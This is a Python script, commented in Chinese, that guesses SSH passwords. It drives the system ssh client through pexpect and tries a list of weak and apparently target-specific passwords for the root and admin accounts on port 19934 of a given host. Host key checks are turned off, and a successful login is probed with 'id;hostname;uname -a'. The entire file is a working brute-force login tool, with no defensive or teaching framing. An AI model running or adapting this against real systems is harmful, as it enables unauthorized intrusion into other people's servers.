#!/usr/bin/env python3
# 串行、限速的 SSH 口令核对（pexpect 驱动系统 ssh，无需 sshpass/paramiko）
# 用法: ssh_try.py <host> [delay=3]
import sys, time, pexpect
PASSWORDS = ["admin123","Admin123","ADMIN123","Admin@123","xpayb123","xpayb@2026",
             "vodcms","admin888","123456","admin","admin1234","Admin1234","admin@123","admin2026"]
USERS = ["root","admin"]
def attempt(host,user,pw):
    cmd=(f"ssh -p 19934 -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null "
         f"-o PreferredAuthentications=password -o PubkeyAuthentication=no "
         f"-o NumberOfPasswordPrompts=1 -o ConnectTimeout=12 -o LogLevel=ERROR {user}@{host}")
    c=pexpect.spawn("/bin/sh",["-c",cmd],timeout=20,encoding="utf-8")
    try:
        if c.expect([r"[Pp]assword:",r"Permission denied",pexpect.EOF,pexpect.TIMEOUT],timeout=25)==0:
            c.sendline(pw)
            j=c.expect([r"Permission denied",pexpect.EOF,pexpect.TIMEOUT,r"[$#] "],timeout=25)
            if j==0: return "DENIED"
            if j==3:
                c.sendline("id;hostname;uname -a"); return "SUCCESS"
            return "ANOMALY"
        return "DENIED"
    finally:
        c.close(force=True)
host=sys.argv[1]; d=float(sys.argv[2]) if len(sys.argv)>2 else 3.0
for pw in PASSWORDS:
    for u in USERS:
        print(host,u,pw,attempt(host,u,pw),flush=True); time.sleep(d)